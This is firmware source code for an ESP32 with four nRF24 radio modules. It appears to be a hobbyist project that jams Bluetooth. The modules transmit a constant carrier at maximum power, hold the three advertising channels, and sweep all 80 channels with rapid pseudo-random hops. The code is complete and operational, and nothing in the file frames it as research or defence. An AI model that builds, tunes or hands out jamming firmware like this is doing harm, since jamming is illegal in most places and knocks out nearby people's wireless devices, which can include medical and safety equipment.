// Bluetooth Jammer - Brutal Mode
// Goal: Crush Bluetooth with maximum power
// - All 4 modules focused only on Bluetooth channels
// - Number of hops increased to 2000 for extreme density
// - Advertising channels (37, 38, 39) prioritized in every cycle
// - Rapid sweep with minimal delays for maximum impact
// - WiFi disabled for now to focus all resources on Bluetooth

#include "RF24.h"
#include <SPI.h>
#include "esp_bt.h"
#include "esp_wifi.h"
#include "esp_task_wdt.h"

SPIClass hspi(HSPI);
SPIClass vspi(VSPI);
RF24 radio1(26, 15);  // Module 1 HSPI
RF24 radio2(27, 25);  // Module 2 HSPI
RF24 radio3(4, 2);    // Module 3 VSPI
RF24 radio4(16, 17);  // Module 4 VSPI

uint8_t payload[32];

void configureRadio(RF24 &radio, byte channel) {
  radio.setAutoAck(false);
  radio.stopListening();
  radio.setRetries(0, 0);
  radio.setPALevel(RF24_PA_MAX, true);
  radio.setDataRate(RF24_1MBPS);
  radio.setCRCLength(RF24_CRC_DISABLED);
  radio.setPayloadSize(32);
  radio.startConstCarrier(RF24_PA_MAX, channel);
}

void setup() {
  esp_task_wdt_deinit();
  Serial.begin(115200);
  delay(500);

  esp_bt_controller_deinit();
  esp_wifi_stop();
  esp_wifi_deinit();
  esp_wifi_disconnect();

  memset(payload, 0xFF, 32);

  pinMode(15, OUTPUT); digitalWrite(15, HIGH);
  pinMode(25, OUTPUT); digitalWrite(25, HIGH);
  pinMode(2, OUTPUT);  digitalWrite(2, HIGH);
  pinMode(17, OUTPUT); digitalWrite(17, HIGH);

  hspi.begin(14, 12, 13);
  vspi.begin(18, 19, 23);
  delay(100);

  Serial.println("========================================");
  Serial.println("   BLUETOOTH JAMMER - BRUTAL MODE        ");
  Serial.println("========================================");

  Serial.print("[M1] ");
  bool m1 = radio1.begin(&hspi);
  if (m1 && radio1.isChipConnected()) { configureRadio(radio1, 37); Serial.println("OK"); }
  else Serial.println("HATA!");

  Serial.print("[M2] ");
  bool m2 = radio2.begin(&hspi);
  if (m2 && radio2.isChipConnected()) { configureRadio(radio2, 38); Serial.println("OK"); }
  else Serial.println("HATA!");

  Serial.print("[M3] ");
  bool m3 = radio3.begin(&vspi);
  if (m3 && radio3.isChipConnected()) { configureRadio(radio3, 39); Serial.println("OK"); }
  else Serial.println("HATA!");

  Serial.print("[M4] ");
  bool m4 = radio4.begin(&vspi);
  if (m4 && radio4.isChipConnected()) { configureRadio(radio4, 0); Serial.println("OK"); }
  else Serial.println("HATA!");

  Serial.println("[BASLADI] BLUETOOTH JAMMER - BRUTAL MODE");
}

#define ADV_37 37
#define ADV_38 38
#define ADV_39 39

void loop() {
  // Priority 1: Advertising channels
  for (int i=0; i<50; i++) {
    radio1.setChannel(ADV_37);
    radio2.setChannel(ADV_38);
    radio3.setChannel(ADV_39);
  }

  // All modules: Bluetooth channels 0-79 ultra-fast pseudo-random hopping (2000 hops)
  for (int i=0; i<2000; i++) {
    radio1.setChannel(random(80));  // channels 0-79
    radio2.setChannel(random(80));  // channels 0-79
    radio3.setChannel(random(80));  // channels 0-79
    radio4.setChannel(random(80));  // channels 0-79
  }
}